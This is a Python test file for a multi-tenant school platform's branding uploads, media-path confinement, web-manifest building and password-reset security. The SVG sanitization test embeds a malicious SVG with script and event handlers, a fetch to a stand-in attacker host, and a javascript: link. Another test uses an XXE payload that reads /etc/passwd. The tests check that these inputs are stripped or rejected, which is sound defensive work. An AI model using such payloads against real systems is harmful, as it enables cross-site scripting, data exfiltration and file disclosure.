"""Phase E7.1 Tests — Isolated Platform/Tenant Branding, SVG Sanitization, Manifest & Account Security."""
from __future__ import annotations

import ast
import sys
import tempfile
import unittest
from pathlib import Path

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.modules.auth.password_policy import (  # noqa: E402
    DEFAULT_THEME_PREFERENCE,
    FORGOT_PASSWORD_RATE_LIMIT_MAX,
    PASSWORD_RESET_TTL_MINUTES,
    SlidingWindowRateLimiter,
    build_bilingual_reset_notification,
    build_generic_forgot_password_response,
    generate_reset_token_and_otp,
    hash_reset_secret,
    validate_strong_password,
    validate_theme_preference,
)
from app.modules.branding.asset_security import (  # noqa: E402
    MAX_AVATAR_BYTES,
    assert_confined_media_url,
    build_dynamic_manifest,
    cleanup_replaced_media_file,
    resolve_manifest_scope_for_host,
    sanitize_svg_bytes,
    store_confined_media_asset,
    validate_and_sanitize_image_bytes,
    validate_tenant_slug_for_media,
)

# Minimal valid binary headers for image magic-byte validation tests
VALID_PNG_A = b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + b"A" * 32
VALID_PNG_B = b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + b"B" * 32
VALID_JPG = b"\xff\xd8\xff\xe0\x00\x10JFIF" + b"\x00" * 24
VALID_WEBP = b"RIFF\x24\x00\x00\x00WEBP" + b"\x00" * 20
VALID_ICO = b"\x00\x00\x01\x00\x01\x00\x10\x10" + b"\x00" * 16


def _extract_alembic_heads(versions_dir: Path) -> tuple[list[str], dict[str, str | None]]:
    revs: dict[str, str | None] = {}
    for py_file in sorted(versions_dir.glob("*.py")):
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        rev = None
        down = None
        for node in tree.body:
            if isinstance(node, ast.Assign):
                for target in node.targets:
                    if isinstance(target, ast.Name) and target.id == "revision":
                        rev = ast.literal_eval(node.value)
                    elif isinstance(target, ast.Name) and target.id == "down_revision":
                        down = ast.literal_eval(node.value)
            elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
                if node.target.id == "revision" and node.value is not None:
                    rev = ast.literal_eval(node.value)
                elif node.target.id == "down_revision" and node.value is not None:
                    down = ast.literal_eval(node.value)
        if rev:
            revs[str(rev)] = str(down) if down is not None else None
    referenced = {d for d in revs.values() if d is not None}
    heads = [r for r in revs if r not in referenced]
    return heads, revs


class TestPhaseE71MigrationsAndContracts(unittest.TestCase):
    def test_control_plane_single_head_0003(self) -> None:
        heads, revs = _extract_alembic_heads(BACKEND_ROOT / "alembic_control" / "versions")
        self.assertEqual(len(heads), 1, f"Expected single control Alembic head, found: {heads}")
        self.assertEqual(
            revs["0003_platform_branding_and_profiles"],
            "0002_external_db_and_domains",
        )
        src = (
            BACKEND_ROOT / "alembic_control" / "versions" / "0003_platform_branding_and_profiles.py"
        ).read_text(encoding="utf-8")
        for token in (
            "platform_branding",
            "platform_name_en",
            "platform_name_ar",
            "logo_light_url",
            "logo_dark_url",
            "favicon_url",
            "apple_touch_icon_url",
            "/media/platform/branding/%",
            "platform_users",
            "obsidian-midnight",
            "platform_password_reset_tokens",
            "token_hash",
        ):
            self.assertIn(token, src)

    def test_tenant_plane_single_head_0012(self) -> None:
        heads, revs = _extract_alembic_heads(BACKEND_ROOT / "alembic_tenant" / "versions")
        self.assertEqual(len(heads), 1, f"Expected single tenant Alembic head, found: {heads}")
        self.assertIn("0012_user_profiles_and_security", revs)
        self.assertEqual(
            revs["0012_user_profiles_and_security"],
            "0011_ai_copilot_suite",
        )
        src = (
            BACKEND_ROOT / "alembic_tenant" / "versions" / "0012_user_profiles_and_security.py"
        ).read_text(encoding="utf-8")
        for token in (
            "avatar_url",
            "theme_preference",
            "obsidian-midnight",
            "phone",
            "password_changed_at",
            "password_reset_tokens",
            "token_hash",
            "otp_hash",
            "trg_audit_password_reset_tokens",
        ):
            self.assertIn(token, src)

    def test_router_and_main_registration_contracts(self) -> None:
        main_src = (BACKEND_ROOT / "app" / "main.py").read_text(encoding="utf-8")
        self.assertIn("platform_branding_router", main_src)

        branding_src = (
            BACKEND_ROOT / "app" / "modules" / "branding" / "branding_router.py"
        ).read_text(encoding="utf-8")
        for route_sig in (
            "/api/v1/platform/bootstrap",
            "/api/v1/super-admin/platform-branding",
            "/api/v1/super-admin/platform-branding/assets",
            "/manifest.webmanifest",
            "apple_touch_icon_url",
            "official_stamp_url",
            "principal_signature_url",
            "hide_platform_branding",
        ):
            self.assertIn(route_sig, branding_src)

        auth_src = (BACKEND_ROOT / "app" / "modules" / "auth" / "router.py").read_text(
            encoding="utf-8"
        )
        for route_sig in (
            '"/me/profile"',
            '"/me/avatar"',
            '"/me/change-password"',
            '"/forgot-password"',
            '"/reset-password"',
            "revoke_all_user_refresh_tokens",
            "PASSWORD_CHANGED",
            "PASSWORD_RESET_COMPLETED",
            "notification_outbox",
        ):
            self.assertIn(route_sig, auth_src)

        ext_db_src = (
            BACKEND_ROOT / "app" / "modules" / "admin_cms" / "external_db_and_domains_router.py"
        ).read_text(encoding="utf-8")
        self.assertIn("LATEST_TENANT_SCHEMA_VERSION =", ext_db_src)


class TestIsolatedMediaConfinementAndCleanup(unittest.TestCase):
    def test_platform_vs_tenant_branding_confinement_and_auto_cleanup(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            media_root = Path(tmpdir)

            # Platform logo upload -> strictly /media/platform/branding/
            plat_url_1, plat_path_1, cleaned_1 = store_confined_media_asset(
                media_root=media_root,
                scope_prefix="platform",
                category="branding",
                asset_prefix="logo-light",
                raw_bytes=VALID_PNG_A,
                content_type="image/png",
            )
            self.assertTrue(plat_url_1.startswith("/media/platform/branding/logo-light-"))
            self.assertTrue(plat_url_1.endswith(".png"))
            self.assertTrue(plat_path_1.is_file())
            self.assertFalse(cleaned_1)

            # Tenant A logo upload -> strictly /media/future-academy-ye/branding/
            ten_a_url_1, ten_a_path_1, _ = store_confined_media_asset(
                media_root=media_root,
                scope_prefix="future-academy-ye",
                category="branding",
                asset_prefix="logo-light",
                raw_bytes=VALID_PNG_A,
                content_type="image/png",
            )
            self.assertTrue(
                ten_a_url_1.startswith("/media/future-academy-ye/branding/logo-light-")
            )
            self.assertTrue(ten_a_path_1.is_file())

            # Replacing Tenant A logo deletes old Tenant A file, NEVER touches Platform file
            ten_a_url_2, ten_a_path_2, cleaned_old = store_confined_media_asset(
                media_root=media_root,
                scope_prefix="future-academy-ye",
                category="branding",
                asset_prefix="logo-light",
                raw_bytes=VALID_PNG_B,
                content_type="image/png",
                old_url=ten_a_url_1,
            )
            self.assertNotEqual(ten_a_url_1, ten_a_url_2)
            self.assertTrue(cleaned_old)
            self.assertFalse(ten_a_path_1.exists())
            self.assertTrue(ten_a_path_2.is_file())
            self.assertTrue(plat_path_1.is_file())

            # Forged cross-tenant cleanup attempt must NOT delete Tenant A's file from Tenant B's scope
            deleted_cross = cleanup_replaced_media_file(
                media_root=media_root,
                scope_prefix="al-noor-academy",
                category="branding",
                old_url=ten_a_url_2,
                new_url="/media/al-noor-academy/branding/logo-light-deadbeef1234.png",
            )
            self.assertFalse(deleted_cross)
            self.assertTrue(ten_a_path_2.is_file())

    def test_cross_tenant_and_traversal_url_rejection(self) -> None:
        with self.assertRaises(ValueError):
            validate_tenant_slug_for_media("platform")
        with self.assertRaises(ValueError):
            validate_tenant_slug_for_media("../etc")
        with self.assertRaises(ValueError):
            assert_confined_media_url(
                "/media/other-school/branding/logo-123456.png",
                scope_prefix="future-academy-ye",
                category="branding",
            )
        with self.assertRaises(ValueError):
            assert_confined_media_url(
                "/media/platform/branding/logo-123456.png",
                scope_prefix="future-academy-ye",
                category="branding",
            )
        with self.assertRaises(ValueError):
            assert_confined_media_url(
                "/media/future-academy-ye/branding/../avatars/escape.png",
                scope_prefix="future-academy-ye",
                category="branding",
            )
        with self.assertRaises(ValueError):
            assert_confined_media_url(
                "https://evil.example.com/logo.png",
                scope_prefix="platform",
                category="branding",
            )

        ok = assert_confined_media_url(
            "/media/future-academy-ye/branding/favicon-abc123def456.ico",
            scope_prefix="future-academy-ye",
            category="branding",
        )
        self.assertEqual(ok, "/media/future-academy-ye/branding/favicon-abc123def456.ico")

    def test_avatar_confinement_size_limit_and_svg_ico_blocking(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            media_root = Path(tmpdir)

            # Valid tenant avatar PNG + replacement cleanup
            av1, path1, _ = store_confined_media_asset(
                media_root=media_root,
                scope_prefix="future-academy-ye",
                category="avatars",
                asset_prefix="user-42",
                raw_bytes=VALID_PNG_A,
                content_type="image/png",
                allow_svg=False,
                allow_ico=False,
                max_bytes=MAX_AVATAR_BYTES,
            )
            self.assertTrue(av1.startswith("/media/future-academy-ye/avatars/user-42-"))
            self.assertTrue(path1.is_file())

            av2, path2, cleaned = store_confined_media_asset(
                media_root=media_root,
                scope_prefix="future-academy-ye",
                category="avatars",
                asset_prefix="user-42",
                raw_bytes=VALID_WEBP,
                content_type="image/webp",
                old_url=av1,
                allow_svg=False,
                allow_ico=False,
                max_bytes=MAX_AVATAR_BYTES,
            )
            self.assertTrue(av2.endswith(".webp"))
            self.assertTrue(cleaned)
            self.assertFalse(path1.exists())
            self.assertTrue(path2.is_file())

            # Platform Super Admin avatar -> strictly /media/platform/avatars/
            plat_av, plat_path, _ = store_confined_media_asset(
                media_root=media_root,
                scope_prefix="platform",
                category="avatars",
                asset_prefix="user-1",
                raw_bytes=VALID_JPG,
                content_type="image/jpeg",
                allow_svg=False,
                allow_ico=False,
                max_bytes=MAX_AVATAR_BYTES,
            )
            self.assertTrue(plat_av.startswith("/media/platform/avatars/user-1-"))
            self.assertTrue(plat_path.is_file())

            # SVG & ICO must be blocked for avatars
            safe_svg = b'<svg xmlns="http://www.w3.org/2000/svg"><circle cx="10" cy="10" r="8"/></svg>'
            with self.assertRaises(ValueError):
                validate_and_sanitize_image_bytes(
                    safe_svg, "image/svg+xml", allow_svg=False, allow_ico=False
                )
            with self.assertRaises(ValueError):
                validate_and_sanitize_image_bytes(
                    VALID_ICO, "image/x-icon", allow_svg=False, allow_ico=False
                )

            # Oversized avatar (> 2 MB) must be rejected
            oversized_png = VALID_PNG_A + (b"\x00" * (MAX_AVATAR_BYTES + 1))
            with self.assertRaises(ValueError):
                validate_and_sanitize_image_bytes(
                    oversized_png,
                    "image/png",
                    allow_svg=False,
                    allow_ico=False,
                    max_bytes=MAX_AVATAR_BYTES,
                )


class TestImageValidationAndSvgSanitization(unittest.TestCase):
    def test_valid_image_magic_bytes_and_forged_rejection(self) -> None:
        _, ext_png = validate_and_sanitize_image_bytes(VALID_PNG_A, "image/png")
        _, ext_jpg = validate_and_sanitize_image_bytes(VALID_JPG, "image/jpeg")
        _, ext_webp = validate_and_sanitize_image_bytes(VALID_WEBP, "image/webp")
        _, ext_ico = validate_and_sanitize_image_bytes(VALID_ICO, "image/x-icon")
        self.assertEqual((ext_png, ext_jpg, ext_webp, ext_ico), (".png", ".jpg", ".webp", ".ico"))

        # Forged HTML disguised as image/png must fail magic-byte validation
        with self.assertRaises(ValueError):
            validate_and_sanitize_image_bytes(b"<script>alert(1)</script>", "image/png")

    def test_svg_xss_stripping_and_xxe_rejection(self) -> None:
        malicious_svg = (
            b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            b'onload="alert(1)">'
            b"<defs><linearGradient id='grad1'><stop offset='0%' stop-color='#1e3a8a'/></linearGradient></defs>"
            b"<script>fetch('https://evil.test/steal')</script>"
            b"<foreignObject><body><iframe src='https://evil.test'/></body></foreignObject>"
            b'<a xlink:href="javascript:alert(2)"><rect width="50" height="50" onclick="hack()" '
            b'fill="url(#grad1)" style="background:url(https://evil.test/track.png)"/></a>'
            b'<use xlink:href="#grad1"/>'
            b'<image href="https://evil.test/exfil.png" width="10" height="10"/>'
            b"</svg>"
        )
        cleaned_bytes = sanitize_svg_bytes(malicious_svg)
        cleaned = cleaned_bytes.decode("utf-8").lower()

        self.assertIn("<svg", cleaned)
        self.assertIn("#grad1", cleaned)
        for forbidden in (
            "<script",
            "foreignobject",
            "<iframe",
            "onload",
            "onclick",
            "javascript:",
            "https://evil.test",
        ):
            self.assertNotIn(forbidden, cleaned)

        # XXE DOCTYPE/ENTITY declarations must be rejected outright
        xxe_svg = b'<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>'
        with self.assertRaises(ValueError):
            sanitize_svg_bytes(xxe_svg)


class TestHostAwareDynamicManifest(unittest.TestCase):
    def test_host_resolution_and_hide_platform_branding(self) -> None:
        platform_branding = {
            "platform_name_en": "School Education Cloud",
            "platform_name_ar": "سحابة التعليم المدرسي",
            "apple_touch_icon_url": "/media/platform/branding/touch-icon-aaa111.png",
            "primary_color": "#1E3A8A",
        }
        tenant_branding = {
            "slug": "future-academy-ye",
            "brand_name_en": "Future Academy International",
            "brand_name_ar": "أكاديمية المستقبل الدولية",
            "apple_touch_icon_url": "/media/future-academy-ye/branding/touch-icon-bbb222.png",
            "primary_color": "#0F766E",
        }

        # Root domain, www, and /super-admin referer -> Platform scope
        self.assertEqual(
            resolve_manifest_scope_for_host(host="edu-ye.online"), ("platform", None)
        )
        self.assertEqual(
            resolve_manifest_scope_for_host(host="www.edu-ye.online"), ("platform", None)
        )
        self.assertEqual(
            resolve_manifest_scope_for_host(
                host="future-academy-ye.edu-ye.online",
                referer="https://edu-ye.online/super-admin/tenants",
            ),
            ("platform", None),
        )

        # Tenant subdomain & custom school domain -> Tenant scope
        self.assertEqual(
            resolve_manifest_scope_for_host(host="future-academy-ye.edu-ye.online"),
            ("tenant", "future-academy-ye"),
        )
        self.assertEqual(
            resolve_manifest_scope_for_host(host="erp.schoolname.edu.ye"),
            ("tenant", "erp.schoolname.edu.ye"),
        )

        # Platform manifest serves strictly /media/platform/branding/*
        plat_manifest = build_dynamic_manifest(
            scope="platform",
            platform_branding=platform_branding,
            locale="en",
        )
        self.assertEqual(plat_manifest["branding_scope"], "platform")
        self.assertEqual(plat_manifest["name"], "School Education Cloud")
        self.assertTrue(plat_manifest["icons"][0]["src"].startswith("/media/platform/branding/"))

        # Tenant manifest with hide_platform_branding=True strips ALL platform references
        wl_manifest = build_dynamic_manifest(
            scope="tenant",
            platform_branding=platform_branding,
            tenant_branding=tenant_branding,
            locale="en",
            hide_platform_branding=True,
        )
        self.assertEqual(wl_manifest["branding_scope"], "tenant")
        self.assertEqual(wl_manifest["name"], "Future Academy International")
        self.assertTrue(
            wl_manifest["icons"][0]["src"].startswith("/media/future-academy-ye/branding/")
        )
        self.assertNotIn("description", wl_manifest)
        self.assertNotIn("School Education Cloud", str(wl_manifest))

        # Tenant manifest with hide_platform_branding=False keeps tenant icon + localized attribution
        non_wl_manifest = build_dynamic_manifest(
            scope="tenant",
            platform_branding=platform_branding,
            tenant_branding=tenant_branding,
            locale="ar",
            hide_platform_branding=False,
        )
        self.assertEqual(non_wl_manifest["dir"], "rtl")
        self.assertIn("سحابة التعليم المدرسي", non_wl_manifest["description"])


class TestPasswordPolicyResetAndRateLimiting(unittest.TestCase):
    def test_theme_preference_and_strong_password_policy(self) -> None:
        self.assertEqual(DEFAULT_THEME_PREFERENCE, "obsidian-midnight")
        self.assertEqual(validate_theme_preference(None), "obsidian-midnight")
        self.assertEqual(validate_theme_preference("emerald-sanctuary"), "emerald-sanctuary")
        with self.assertRaises(ValueError):
            validate_theme_preference("neon-cyberpunk")

        # Strong password passes
        validate_strong_password("Sanaa#2026Secure!")

        # Weak passwords fail
        for weak in (
            "short1!",
            "password123",
            "alllowercase1!",
            "ALLUPPERCASE1!",
            "NoDigitsHere!",
            "NoSymbolHere123",
        ):
            with self.assertRaises(ValueError, msg=f"Expected weak password rejection for {weak!r}"):
                validate_strong_password(weak)

    def test_reset_token_hashing_anti_enumeration_and_rate_limiter(self) -> None:
        raw_token, token_hash, raw_otp, otp_hash = generate_reset_token_and_otp()
        self.assertGreaterEqual(len(raw_token), 32)
        self.assertEqual(len(raw_otp), 6)
        self.assertTrue(raw_otp.isdigit())
        self.assertEqual(hash_reset_secret(raw_token), token_hash)
        self.assertEqual(hash_reset_secret(raw_otp), otp_hash)
        self.assertNotEqual(raw_token, token_hash)

        # Anti-enumeration generic 200 payload is identical for any user/non-user
        resp_ar = build_generic_forgot_password_response("ar")
        resp_en = build_generic_forgot_password_response("en")
        self.assertEqual(resp_ar["status"], "ok")
        self.assertEqual(resp_ar["expires_in_minutes"], PASSWORD_RESET_TTL_MINUTES)
        self.assertEqual(resp_en["expires_in_minutes"], 15)

        subj_ar, body_ar = build_bilingual_reset_notification(
            locale="ar",
            full_name_en="Ahmed Ali",
            full_name_ar="أحمد علي",
            raw_token=raw_token,
            raw_otp=raw_otp,
            host_base_url="https://future-academy-ye.edu-ye.online",
        )
        self.assertIn("إعادة تعيين", subj_ar)
        self.assertIn(raw_otp, body_ar)
        self.assertIn(raw_token, body_ar)

        # Rate limiter allows exactly FORGOT_PASSWORD_RATE_LIMIT_MAX requests per window
        limiter = SlidingWindowRateLimiter(max_requests=FORGOT_PASSWORD_RATE_LIMIT_MAX, window_seconds=900)
        key = "future-academy-ye:user@school.edu.ye"
        for i in range(FORGOT_PASSWORD_RATE_LIMIT_MAX):
            allowed, _ = limiter.check_and_record(key, now_ts=1000.0 + i)
            self.assertTrue(allowed)
        blocked, remaining = limiter.check_and_record(key, now_ts=1010.0)
        self.assertFalse(blocked)
        self.assertEqual(remaining, 0)
        # After 15 minutes window expires, allowed again
        allowed_after, _ = limiter.check_and_record(key, now_ts=1950.0)
        self.assertTrue(allowed_after)

    def test_subdomain_auth_tokens_and_handoff_exemptions(self) -> None:
        from app.core.billing_gate import is_billing_gate_exempt_path
        from app.core.security import create_access_token, create_refresh_token, decode_jwt_token

        access_tok, _, _ = create_access_token(
            tenant_id="tenant-alwaha-id",
            user_id="user-1",
            campus_ids=[],
            roles=["SUPER_ADMIN"],
            extra_claims={"tenant_slug": "alwaha"},
        )
        refresh_tok, _, _ = create_refresh_token(
            tenant_id="tenant-alwaha-id",
            user_id="user-1",
            campus_ids=[],
            roles=["SUPER_ADMIN"],
            extra_claims={"tenant_slug": "alwaha"},
        )
        self.assertEqual(decode_jwt_token(access_tok, expected_type="access").get("tenant_slug"), "alwaha")
        self.assertEqual(decode_jwt_token(refresh_tok, expected_type="refresh").get("tenant_slug"), "alwaha")
        self.assertTrue(is_billing_gate_exempt_path("/api/v1/auth/discover-login", "POST"))
        self.assertTrue(is_billing_gate_exempt_path("/api/v1/auth/handoff/exchange", "POST"))


if __name__ == "__main__":
    unittest.main()
